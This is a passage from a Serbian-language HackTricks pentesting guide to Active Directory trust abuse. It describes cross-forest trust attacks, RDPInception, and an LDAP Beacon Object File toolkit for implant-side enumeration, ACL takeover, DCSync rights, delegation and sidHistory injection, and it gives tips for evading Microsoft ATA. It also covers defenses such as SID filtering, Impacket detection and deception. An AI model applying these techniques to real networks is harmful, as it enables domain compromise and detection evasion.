U ovom scenariju **vašem domenu se veruje** u spoljnom domenu, što vam daje **neutvrđene dozvole** nad njim. Potrebno je da utvrdite **koji bezbednosni principi iz vašeg domena imaju koji nivo pristupa spoljnom domenu** , a zatim pokušate da to iskoristite:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Spoljni domen šume – jednosmerno (odlazno) poverenje

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

U ovom scenariju **vaš domen** **dodeljuje poverenje** za određene **privilegije** bezbednosnim principima iz **drugog domena**.

Međutim, kada **domenu veruje** domen koji mu ukazuje poverenje, domen kojem se veruje **kreira korisnika** sa **predvidljivim imenom** i kao **lozinku koristi lozinku poverenja**. To znači da je moguće **pristupiti korisničkom nalogu u domenu koji ukazuje poverenje i tako ući u domen kojem se veruje** , popisati njegove resurse i pokušati da se steknu dodatne privilegije:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Drugi način da se ugrozi domen kojem se veruje jeste pronalaženje [**pouzdane SQL veze**](abusing-ad-mssql.md#mssql-trusted-links) kreirane u **suprotnom smeru** od poverenja između domena (što nije često).

Други начин да се компромитује поуздани домен јесте да се сачека на рачунару на који **корисник из поузданог домена може да приступи** како би се пријавио путем **RDP-а**. Затим би нападач могао да убаци код у процес RDP сесије и одатле **приступи изворном домену жртве** .\
Штавише, ако је **жртва прикључила свој чврсти диск**, нападач би из процеса **RDP сесије** могао да постави **задња врата** у **директоријум за покретање са чврстог диска**. Ова техника се назива **RDPInception.**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Ублажавање злоупотребе поверења између домена

### <span class="translation-source-anchor" id="sid-filtering"></span>**Филтрирање SID-ова:**

- Ризик од напада који користе атрибут историје SID-ова преко поверења између шума ублажава се филтрирањем SID-ова, које је подразумевано активирано за сва поверења између шума. Ово се заснива на претпоставци да су поверења унутар шуме безбедна, при чему се шума, а не домен, сматра безбедносном границом, у складу са ставом компаније Microsoft.
- Међутим, постоји једна зачкољица: филтрирање SID-ова може да поремети рад апликација и приступ корисника, због чега се понекад деактивира.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Селективна аутентификација:**

- Код поверења између шума, коришћење селективне аутентификације осигурава да се корисници из две шуме не аутентификују аутоматски. Уместо тога, потребне су изричите дозволе да би корисници приступили доменима и серверима у домену или шуми која указује поверење.
- Важно је напоменути да ове мере не штите од злоупотребе контекста именовања конфигурације који омогућава упис (NC) нити од напада на налог поверења.

[**Више информација о поверењима између домена на сајту ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Злоупотреба AD-а заснована на LDAP-у из импланата на хосту

[Збирка LDAP BOF-ова](https://github.com/P0142/LDAP-Bof-Collection) поново имплементира LDAP примитиве налик онима у алату bloodyAD као x64 Beacon Object Files који се извршавају у потпуности унутар импланата на хосту (нпр. Adaptix C2). Оператери компајлирају пакет помоћу `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, учитавају `ldap.axs`, а затим из позивају `ldap <subcommand>`. Сав саобраћај користи тренутни безбедносни контекст пријаве преко LDAP-а (389) са потписивањем/заптивањем или LDAPS-а (636) са аутоматским поверењем у сертификат, тако да нису потребни socks проксији нити артефакти на диску.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>LDAP набрајање на страни импланата

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` и `get-groupmembers` разрешавају кратка имена/путање до OU-а у пуне DN-ове и исписују одговарајуће објекте.
- `get-object`, `get-attribute` и `get-domaininfo` преузимају произвољне атрибуте (укључујући безбедносне дескрипторе), као и метаподатке о шуми/домену из `rootDSE`.
- `get-uac`, `get-spn`, `get-delegation` и `get-rbcd` директно из LDAP-а приказују кандидате за Kerberoasting, поставке делегирања и постојеће дескрипторе [делегирања са ограничењем заснованог на ресурсима](resource-based-constrained-delegation.md).
- `get-acl` и `get-writable --detailed` анализирају DACL како би излистали поверенике, права (GenericAll/WriteDACL/WriteOwner/упис атрибута) и наслеђивање, откривајући непосредне мете за ескалацију привилегија преко ACL-а.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>LDAP примитиве за упис ради ескалације и постојаности

- BOF-ови за креирање објеката (`add-user`, `add-computer`, `add-group`, `add-ou`) омогућавају оператеру да припреми нове безбедносне принципале или машинске налоге тамо где постоје права над OU-ом. `add-groupmember`, `set-password`, `add-attribute` и `set-attribute` директно отимају контролу над циљевима када се открију права за упис својстава.
- Команде усмерене на ACL, као што су `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` и `add-dcsync`, претварају права WriteDACL/WriteOwner над било којим AD објектом у могућност ресетовања лозинки и контроле чланства у групама, или привилегије репликације DCSync, без остављања артефаката у PowerShell-у/ADSI-ју. Одговарајуће команде `remove-*` уклањају уметнуте ACE-ове.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Delegiranje, Kerberoasting i zloupotreba Kerberosa

- `add-spn`/`set-spn` odmah omogućavaju Kerberoasting nad kompromitovanim korisnikom; `add-asreproastable` (UAC prekidač) označava ga za AS-REP roasting bez promene lozinke.
- Makroi za delegiranje (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) menjaju vrednosti atributa `msDS-AllowedToDelegateTo`, UAC zastavice ili `msDS-AllowedToActOnBehalfOfOtherIdentity` iz beacona, omogućavajući napade putem ograničenog/neograničenog delegiranja/RBCD-a i uklanjajući potrebu za udaljenim PowerShell-om ili RSAT-om.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>Ubacivanje sidHistory-ja, premeštanje OU-a i oblikovanje površine napada

- `add-sidhistory` ubacuje privilegovane SID-ove u istoriju SID-ova kontrolisanog principal-a (pogledajte [Ubacivanje SID-History-ja](sid-history-injection.md)), omogućavajući neprimetno nasleđivanje pristupa u potpunosti putem LDAP/LDAPS-a.
- `move-object` menja DN/OU računara ili korisnika, omogućavajući napadaču da premesti resurse u domen delegiranih prava pre upotrebe komandi `set-password`, `add-groupmember` ili `add-spn`. Pogledajte [Premeštanje OU-a i nasleđena prava](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) za dozvole premeštanja i provere nasleđivanja.
- Pažljivo ograničene komande za uklanjanje (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember` itd.) omogućavaju brzo vraćanje promena nakon što operater prikupi akreditive ili uspostavi postojan pristup, uz minimizovanje telemetrije.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure i Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Neke opšte mere odbrane

[**Saznajte više o zaštiti akreditiva ovde.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Odbrambene mere za zaštitu akreditiva**

- **Ograničenja za administratore domena**: Preporučuje se da se administratorima domena dozvoli prijavljivanje samo na kontrolere domena, a da se izbegava njihova upotreba na drugim računarima.
- **Privilegije servisnih naloga**: Servisi ne bi trebalo da rade sa privilegijama administratora domena (DA), radi očuvanja bezbednosti.
- **Vremensko ograničavanje privilegija**: Trajanje zadataka koji zahtevaju privilegije DA treba ograničiti. To se može postići pomoću: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Ublažavanje LDAP relay napada**: Revidirajte ID-ove događaja 2889/3074/3075, a zatim na kontrolerima domena/klijentima nametnite LDAP potpisivanje i LDAPS vezivanje kanala kako biste blokirali LDAP MITM/relay napade.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Identifikacija aktivnosti Impacket-a na nivou protokola

Ako želite da otkrijete uobičajene tehnike napada na AD, **nemojte se oslanjati samo na artefakte pod kontrolom operatera** , kao što su preimenovane binarne datoteke, nazivi servisa, privremene batch datoteke ili putanje izlaznih datoteka. Napravite osnovni profil načina na koji legitimni Windows klijenti generišu [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC i WMI saobraćaj, a zatim potražite **neobičnosti u implementaciji** koje ostaju čak i nakon što operater izmeni `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` ili `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Samostalni kandidati sa visokim stepenom pouzdanosti** (nakon provere u odnosu na vaš sopstveni osnovni profil):
  - Autentifikovani DCE/RPC sa `auth_context_id = 79231 + ctx_id`
  - Popuna za autentifikaciju DCE/RPC-a sastavljena od `0xff`
  - LDAP Kerberos vezivanja koja postavljaju sirovi Kerberos `AP-REQ` direktno u SPNEGO `mechToken`
  - SMB2/3 zahtevi za pregovaranje sa vrednostima `ClientGuid` koje izgledaju kao ASCII
  - WMI `IWbemLevel1Login::NTLMLogin` koji koristi nestandardni imenski prostor `//./root/cimv2`
  - Hardkodirane vrednosti Kerberos nonce-a
- **Bolje ih je koristiti kao karakteristike za korelaciju/ocenjivanje**:
  - Retke ili duplirane Kerberos etype liste, neuobičajeni/izostali `PA-DATA` ili redosled etype vrednosti u TGS-REQ zahtevima koji se razlikuje od izvornog Windows ponašanja
  - NTLM poruke tipa 1 bez informacija o verziji ili poruke tipa 3 sa praznim imenima hostova
  - Sirovi NTLMSSP prenet preko DCE/RPC umesto preko SPNEGO-a, nedostajuća DCE/RPC kontrolna zaglavlja ili nepodudaranja OID-a za SPNEGO/Kerberos
  - Više ovih karakteristika sa istog hosta/korisnika/sesije/vremenskog okvira mnogo je pouzdanije od bilo kog pojedinačnog slabog polja
- **Koristite kao dodatne informacije, a ne kao samostalna upozorenja**:
  - Podrazumevani nazivi datoteka, izlazne putanje, nasumični nazivi servisa, privremeni nazivi grupnih datoteka, podrazumevani nazivi računara i nizovi specifični za alate u HTTP/WebDAV/RDP/MSSQL saobraćaju
  - Operateri ih lako menjaju, pa ih je najbolje koristiti za objašnjenje zašto je klaster koji obuhvata više protokola sumnjiv
- **Operativne napomene**:
  - Neki od ovih signala zahtevaju dešifrovan saobraćaj, [PCAP/Zeek analizu](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW ili uvid na strani servisa
  - Proverite ih u odnosu na Samba/Linux klijente, uređaje i zastareli softver pre nego što ih pretvorite u upozorenja
  - Unapređujte detekcije od dodatnih informacija preko lova na pretnje do upozorenja kako budete sticali poverenje u osnovni obrazac

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Primena tehnika obmane**

- Primena obmane podrazumeva postavljanje zamki, kao što su lažni korisnici ili računari, sa svojstvima poput lozinki koje ne ističu ili oznake „Trusted for Delegation“. Detaljan pristup obuhvata kreiranje korisnika sa određenim pravima ili njihovo dodavanje u grupe sa visokim privilegijama.<sup>[[2]](#references)</sup>
- Praktičan primer uključuje upotrebu alata kao što je: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Više informacija o primeni tehnika obmane možete pronaći na stranici [Deploy-Deception na GitHub-u](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Prepoznavanje obmane**

- **Za korisničke objekte**: Sumnjivi pokazatelji obuhvataju neuobičajen ObjectSID, retke prijave, datume kreiranja i mali broj neuspešnih pokušaja unosa lozinke.
- **Opšti pokazatelji**: Poređenjem atributa potencijalnih lažnih objekata sa atributima pravih objekata mogu se otkriti nedoslednosti. Alati kao što je [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) mogu pomoći u prepoznavanju takve obmane.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Zaobilaženje sistema za detekciju**

- **Zaobilaženje Microsoft ATA detekcije**:
  - **Enumeracija korisnika**: Izbegavanje enumeracije sesija na kontrolerima domena kako bi se sprečila ATA detekcija.
  - **Impersonacija tiketa**: Korišćenje ključeva **aes** za kreiranje tiketa pomaže u izbegavanju detekcije jer se ne prelazi na NTLM.
  - **DCSync napadi**: Preporučuje se izvršavanje sa računara koji nije kontroler domena kako bi se izbegla ATA detekcija, jer će direktno izvršavanje sa kontrolera domena pokrenuti upozorenja.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Vodič za napade na poverenja domena](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Falsifikovanje poverenja radi obmane u usluzi Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [Od administratora domena do administratora preduzeća](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [LDAP BOF kolekcija – LDAP alat za Active Directory eksploataciju u memoriji](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! Pretvaranje NTLM heševa u oružje za upotrebu kao liste reči](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF (NetExec AD Lab) – Pirati](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Analiza alata Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: Preuzimanje naloga u usluzi Active Directory putem Netlogon-a](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - Kako upravljati promenama u bezbednim Netlogon kanalima veze povezanih sa CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Putovanje kroz zaboravljene Null Session i MS-RPC interfejse](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [SID filter kao bezbednosna granica između domena? (4. deo) - Istraživanje zaobilaženja SID filtriranja](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [SID filter kao bezbednosna granica između domena? (5. deo) - Napad na poverenje pomoću Golden GMSA - od podređenog do nadređenog domena](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [SID filter kao bezbednosna granica između domena? (6. deo) - Napad na poverenje promenom šeme - od podređenog do nadređenog domena](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [Od DA do EA pomoću ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Uspon od administratora podređenog domena do administratora preduzeća za 5 minuta zloupotrebom AD CS-a, nastavak](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [Adut u rukavu: osmišljavanje DACL bekdorova za Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Izvorni kôd modula NetExec pre2k](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - atribut msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Pirat](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
